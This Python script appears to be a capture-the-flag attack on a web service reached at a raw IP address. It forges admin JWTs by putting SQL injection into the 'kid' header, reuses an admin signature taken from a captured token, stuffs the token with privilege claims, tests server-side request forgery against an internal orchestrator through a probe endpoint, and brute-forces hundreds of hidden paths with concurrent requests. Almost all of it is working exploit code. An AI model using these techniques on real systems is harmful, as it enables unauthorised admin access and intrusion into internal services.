import base64,hmac,hashlib,json,time,urllib.request,urllib.error,concurrent.futures
B="http://20.207.193.56:8796"; KEY=b"mykey42"
ADMIN=open('admin_token.txt').read().strip()
ac=json.loads(base64.urlsafe_b64decode(ADMIN.split('.')[1]+'='*(-len(ADMIN.split('.')[1])%4)))
SIG=ac['adm_sig']; EMAIL=ac['email']
def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()
def mk(extra, kid="' UNION SELECT 'mykey42' -- "):
    h=b64u(json.dumps({"alg":"HS256","typ":"JWT","kid":kid},separators=(",",":")).encode())
    p={"email":EMAIL,"role":"admin","exp":int(time.time())+86400,"adm_sig":SIG}
    p.update(extra)
    p=b64u(json.dumps(p,separators=(",",":")).encode())
    sig=b64u(hmac.new(KEY,f"{h}.{p}".encode(),hashlib.sha256).digest())
    return f"{h}.{p}.{sig}"
rich={"scope":"backoffice","admin":True,"backoffice":True,"room":"decisions","aud":"backoffice","iss":"continuum","permissions":["room","decisions","backoffice","admin"],"roles":["admin","backoffice"],"capabilities":["room","decisions"],"grants":["room","decisions"],"is_admin":True,"role_scope":"backoffice"}
TOK=mk(rich)
print("token built", len(TOK))
# verify /api/probe accepts
def probe_health(tok):
    req=urllib.request.Request(B+"/api/probe",data=b'{"url":"http://orchestrator:9000/health"}',headers={"Content-Type":"application/json","Cookie":"ct_session="+tok})
    try:
        with urllib.request.urlopen(req,timeout=15) as r: return r.status,r.read().decode()[:100]
    except urllib.error.HTTPError as e: return e.code,e.read().decode()[:100]
    except Exception as e: return -1,str(e)[:100]
print("probe check:",probe_health(TOK))
words=["room","rooms","decisions","decision","decision-room","decisions-room","board","boardroom","board-room","warroom","war-room","situation-room","control-room","command-center","backoffice","back-office","admin","flag","secret","hq","executive","executive-room","council","chamber","vault","sanctum","inner-sanctum","the-room","the-room-where-it-happens","where-it-happens","real-decisions","room-of-decisions","war-council","council-chamber","board-of-directors","control-plane","ops-room","incident-room","command-room","crisis-room","briefing-room","conference-room","meeting-room","engine-room","machine-room","server-room","preview-room","backroom","backstage","decision-hall","hall-of-decisions","great-room","main-room","inner-room","inner-circle","smoke-filled-room","oval-office","corner-office","c-suite","board-suite","executive-suite","penthouse","ivory-tower","high-command","high-table","top-table","war-table","map-room","wardroom","ready-room","cockpit","helm","wheelhouse","star-chamber","privy-council","caucus","cloakroom","smoking-room","drawing-room","decision-desk","the-board","the-council","the-cabinet","platform","sre","infra","maintainers","core-team","engineering","vote","ballot","override","approve","promote","decide","enter","access","grant","proof","prove","reach","session","me","whoami","status","config","invite","accept","render","preview","warmup","cache","upstreams","operators","staff","console","panel","dashboard"]
paths=[]
for w in words:
    paths += ["/"+w, "/api/"+w, "/backoffice/"+w, "/internal/"+w, "/room/"+w, "/decisions/"+w, "/api/backoffice/"+w, "/api/internal/"+w]
paths=sorted(set(paths))
print("paths",len(paths),flush=True)
def one(p):
    h={"Cookie":"ct_session="+TOK,"Authorization":"Bearer "+TOK}
    try:
        req=urllib.request.Request(B+p,headers=h)
        with urllib.request.urlopen(req,timeout=10) as r: return p,r.status,r.read(120)
    except urllib.error.HTTPError as e: return p,e.code,e.read(80)
    except Exception as e: return p,-1,str(e)[:40].encode()
hits=0
with concurrent.futures.ThreadPoolExecutor(max_workers=20) as ex:
    for p,st,b in ex.map(one,paths):
        if st!=-1 and st!=404 and b"404 Not Found" not in b and p!="/dashboard":
            print("HIT",p,st,b[:150],flush=True); hits+=1
print("DONE hits",hits)
